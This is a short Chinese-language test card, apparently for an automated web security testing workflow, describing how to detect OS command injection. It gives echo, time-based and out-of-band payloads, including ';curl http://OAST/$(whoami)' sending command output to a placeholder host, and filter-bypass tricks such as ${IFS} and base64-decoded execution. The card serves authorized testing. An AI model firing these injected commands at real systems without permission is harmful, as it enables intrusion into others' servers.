---
id: command-injection
wstg: [WSTG-INPV-12]
asvs: [V5.3.1]
classes: [command_injection]
oracle: []
when_to_use: 存在 host/ping/dns/convert/backup 等疑似拼接系统命令的参数
inputs: [endpoint, param]
kill_budget: 15 请求
---

# 命令注入（回显 + 时间 + 外带）

## 步骤

1. 回显：`;id`、`|id`、`$(id)`、`` `id` ``、`%0aid`（换行）。
2. 时间：`;sleep 3`、`|sleep 3`，与基线对比，重复 3 次。
3. 无回显：`;curl http://OAST/$(whoami)` 或 DNS 外带。
4. 过滤绕过：`${IFS}` 代替空格、`sh -c` 包装、base64 解码执行。

## 判据

- 成立：回显 `uid=` / 命令输出，或稳定时延，或 OAST 命中带出命令结果。
- 不成立：仅连接超时且无重复性。

## 证据

原始请求 + 回显片段 / OAST 记录；只执行 `id`、`whoami` 这类无副作用命令。

## 误报陷阱

- 服务端本身慢（大文件处理）→ 先取基线时延。
- 参数被当作纯文本回显。
